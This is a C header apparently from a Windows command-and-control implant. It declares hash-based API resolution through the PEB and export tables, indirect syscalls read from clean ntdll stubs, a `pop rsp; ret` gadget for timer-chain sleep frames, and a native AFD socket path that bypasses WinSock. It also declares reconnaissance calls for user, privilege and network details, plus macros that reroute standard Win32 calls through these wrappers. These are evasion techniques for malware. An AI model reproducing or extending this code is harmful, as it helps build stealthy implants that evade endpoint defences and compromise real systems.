#ifndef C2_WINDOWS_API_H
#define C2_WINDOWS_API_H

/*
 * api.h — Windows kernel32, advapi32, iphlpapi, ws2_32 and bcrypt entry points
 * resolved from the PEB and PE export tables.
 */

#define WIN32_LEAN_AND_MEAN

#include <stddef.h>
#include <stdint.h>

// clang-format off
#include <winsock2.h>
#include <windows.h>
#include <iphlpapi.h>
#include <ws2tcpip.h>
#include <bcrypt.h>
// clang-format on

#include "api_hash.h"
#include "api_registry.h"

typedef struct c2_win_api {
#define C2_API_FIELD(name, field, hash) __typeof__(name) *field;
  C2_KERNEL32_APIS(C2_API_FIELD)
  C2_ADVAPI32_APIS(C2_API_FIELD)
  C2_IPHLPAPI_APIS(C2_API_FIELD)
  C2_WS2_32_APIS(C2_API_FIELD)
  C2_BCRYPT_APIS(C2_API_FIELD)
#undef C2_API_FIELD
} c2_win_api;

extern c2_win_api c2_wa;

/* Module groups resolved on first use, not at startup. KERNEL32 is the base
 * table every caller may assume; the rest are loaded by the code that needs
 * them (identity, network facts, sockets, CSPRNG). */
enum {
  C2_WIN_API_KERNEL32 = 1u << 0,
  C2_WIN_API_ADVAPI32 = 1u << 1,
  C2_WIN_API_IPHLPAPI = 1u << 2,
  C2_WIN_API_WS2_32 = 1u << 3,
  C2_WIN_API_BCRYPT = 1u << 4,
  C2_WIN_API_ALL = (1u << 5) - 1,
};

/* Resolve the base table (kernel32). Returns 0 on success. */
int c2_win_api_init(void);

/* Resolve one or more groups. Returns 0 when every requested group is ready. */
int c2_win_api_ensure(unsigned groups);

/*
 * Indirect native calls. Memory and sleep go through ntdll stubs when their
 * SSNs can be read from a clean stub and a syscall;ret gadget exists; each
 * helper otherwise falls back to the Win32 entry point.
 */
int c2_win_syscall_init(void);
int c2_win_syscall_ready(void);
/* Resolve one native export by name hash to its service number and the
 * syscall instruction inside its clean stub. */
int c2_win_syscall_lookup(uint32_t hash, uint32_t *ssn, void **rip);
/* Executable `pop rsp; ret` gadget for timer-chain syscall frames. */
void *c2_win_syscall_restore_gadget(void);
void *c2_win_alloc(void *preferred, size_t size, uint32_t protect);
int c2_win_protect(void *base, size_t size, uint32_t protect, DWORD *old);
int c2_win_free(void *base);
void c2_win_sleep_ms(uint32_t ms);
int c2_win_query_process_basic(void *info, uint32_t len, uint32_t *returned);
HANDLE c2_win_create_file_a(LPCSTR name, DWORD access, DWORD share,
                            LPSECURITY_ATTRIBUTES security, DWORD disposition,
                            DWORD flags, HANDLE template_file);
BOOL c2_win_delete_file_a(LPCSTR name);
DWORD c2_win_get_file_attributes_a(LPCSTR name);
BOOL c2_win_create_directory_a(LPCSTR path, LPSECURITY_ATTRIBUTES security);
BOOL c2_win_move_file_ex_a(LPCSTR from, LPCSTR to, DWORD flags);
typedef struct {
  uint32_t attributes;
  uint64_t size;
  int64_t last_write_filetime;
} c2_win_file_stat;
int c2_win_stat_file(const char *path, c2_win_file_stat *out);
typedef int (*c2_win_dir_name_cb)(void *ctx, const char *name);
/* Returns 1 when the native enumerator handled the directory (possibly
 * empty), -1 when it is unavailable and the caller must use Win32. */
int c2_win_list_dir(const char *path, c2_win_dir_name_cb cb, void *ctx);
/* 1 elevated, 0 not elevated, -1 when the native path is unavailable. */
int c2_win_token_elevated(void);
HANDLE c2_win_create_thread(LPSECURITY_ATTRIBUTES security, SIZE_T stack,
                            LPTHREAD_START_ROUTINE start, LPVOID arg,
                            DWORD flags, LPDWORD thread_id);
BOOL c2_win_read_file(HANDLE file, LPVOID buf, DWORD to_read, LPDWORD read,
                      LPOVERLAPPED overlapped);
BOOL c2_win_write_file(HANDLE file, LPCVOID buf, DWORD to_write,
                       LPDWORD written, LPOVERLAPPED overlapped);
BOOL c2_win_set_file_pointer_ex(HANDLE file, LARGE_INTEGER distance,
                                PLARGE_INTEGER new_pos, DWORD method);
BOOL c2_win_get_file_size_ex(HANDLE file, PLARGE_INTEGER size);
BOOL c2_win_close_handle(HANDLE handle);
BOOL c2_win_flush_instruction_cache(HANDLE process, PVOID base, SIZE_T size);
void c2_win_get_system_time_as_file_time(LPFILETIME time);
DWORD c2_win_wait_for_single_object(HANDLE handle, DWORD milliseconds);

/*
 * Native device/file helpers used by the AFD socket backend. These bypass the
 * Win32 wrappers and do not fall back to WinSock.
 */
int c2_win_nt_create_file_device(const WCHAR *path, uint32_t path_chars,
                                 uint32_t access, uint32_t share,
                                 uint32_t disposition, uint32_t options,
                                 const void *ea, uint32_t ea_len, HANDLE *out);
uint32_t c2_win_nt_device_io_control(HANDLE file, HANDLE event, void *iosb,
                                     uint32_t code, void *in, uint32_t in_len,
                                     void *out, uint32_t out_len);
uint32_t c2_win_nt_cancel_io_ex(HANDLE file, void *iosb, void *cancel_iosb);

#ifndef C2_WIN_API_NO_MACROS
#define GetCommandLineA() c2_wa.get_command_line_a()
#define GetCurrentProcess() c2_wa.get_current_process()
#define GetCurrentProcessId() c2_wa.get_current_process_id()
#define GetLastError() c2_wa.get_last_error()
#define GetTickCount64() c2_wa.get_tick_count64()

#define CloseHandle(...) c2_win_close_handle(__VA_ARGS__)
#define CreateDirectoryA(...) c2_win_create_directory_a(__VA_ARGS__)
#define CreateFileA(...) c2_win_create_file_a(__VA_ARGS__)
#define CreateEventA(...) c2_wa.create_event_a(__VA_ARGS__)
#define CreateThread(...) c2_win_create_thread(__VA_ARGS__)
#define DeleteFileA(...) c2_win_delete_file_a(__VA_ARGS__)
#define ExitProcess(...) c2_wa.exit_process(__VA_ARGS__)
#define FindClose(...) c2_wa.find_close(__VA_ARGS__)
#define FindFirstFileA(...) c2_wa.find_first_file_a(__VA_ARGS__)
#define FindNextFileA(...) c2_wa.find_next_file_a(__VA_ARGS__)
#define FlushInstructionCache(...) c2_win_flush_instruction_cache(__VA_ARGS__)
#define GetComputerNameA(...) c2_wa.get_computer_name_a(__VA_ARGS__)
#define GetCurrentDirectoryA(...) c2_wa.get_current_directory_a(__VA_ARGS__)
#define GetEnvironmentVariableA(...)                                           \
  c2_wa.get_environment_variable_a(__VA_ARGS__)
#define GetFileAttributesA(...) c2_win_get_file_attributes_a(__VA_ARGS__)
#define GetFileInformationByHandle(...)                                        \
  c2_wa.get_file_information_by_handle(__VA_ARGS__)
#define GetFileSizeEx(...) c2_win_get_file_size_ex(__VA_ARGS__)
#define GetSystemDirectoryA(...) c2_wa.get_system_directory_a(__VA_ARGS__)
#define GetSystemInfo(...) c2_wa.get_system_info(__VA_ARGS__)
#define GetSystemTimeAsFileTime(...)                                           \
  c2_win_get_system_time_as_file_time(__VA_ARGS__)
#define GetTimeZoneInformation(...) c2_wa.get_time_zone_information(__VA_ARGS__)
#define MoveFileExA(...) c2_win_move_file_ex_a(__VA_ARGS__)
#define MultiByteToWideChar(...) c2_wa.multi_byte_to_wide_char(__VA_ARGS__)
#define ReadFile(...) c2_win_read_file(__VA_ARGS__)
#define ResetEvent(...) c2_wa.reset_event(__VA_ARGS__)
#define SetCurrentDirectoryA(...) c2_wa.set_current_directory_a(__VA_ARGS__)
#define SetFilePointerEx(...) c2_win_set_file_pointer_ex(__VA_ARGS__)
#define Sleep(...) c2_win_sleep_ms(__VA_ARGS__)
#define VirtualAlloc(...) c2_win_alloc(__VA_ARGS__)
#define VirtualFree(...) c2_win_free(__VA_ARGS__)
#define VirtualProtect(...) c2_win_protect(__VA_ARGS__)
#define WaitForSingleObject(...) c2_win_wait_for_single_object(__VA_ARGS__)
#define WriteFile(...) c2_win_write_file(__VA_ARGS__)

#define GetUserNameA(...) c2_wa.get_user_name_a(__VA_ARGS__)
#define OpenProcessToken(...) c2_wa.open_process_token(__VA_ARGS__)
#define GetTokenInformation(...) c2_wa.get_token_information(__VA_ARGS__)
#define GetAdaptersAddresses(...) c2_wa.get_adapters_addresses(__VA_ARGS__)

#define WSAStartup(...) c2_wa.wsa_startup(__VA_ARGS__)
#define WSAGetLastError() c2_wa.wsa_get_last_error()
#define closesocket(...) c2_wa.closesocket(__VA_ARGS__)
#define select(...) c2_wa.select(__VA_ARGS__)
#define recv(...) c2_wa.recv(__VA_ARGS__)
#define send(...) c2_wa.send(__VA_ARGS__)
#define shutdown(...) c2_wa.shutdown(__VA_ARGS__)
#define htonl(...) c2_wa.htonl(__VA_ARGS__)
#define inet_ntop(...) c2_wa.inet_ntop(__VA_ARGS__)
#define ioctlsocket(...) c2_wa.ioctlsocket(__VA_ARGS__)
#define setsockopt(...) c2_wa.setsockopt(__VA_ARGS__)
#define getsockopt(...) c2_wa.getsockopt(__VA_ARGS__)
#define socket(...) c2_wa.socket(__VA_ARGS__)
#define connect(...) c2_wa.connect(__VA_ARGS__)
#define getaddrinfo(...) c2_wa.getaddrinfo(__VA_ARGS__)
#define freeaddrinfo(...) c2_wa.freeaddrinfo(__VA_ARGS__)
#define BCryptGenRandom(...) c2_wa.bcrypt_gen_random(__VA_ARGS__)
#endif

#endif
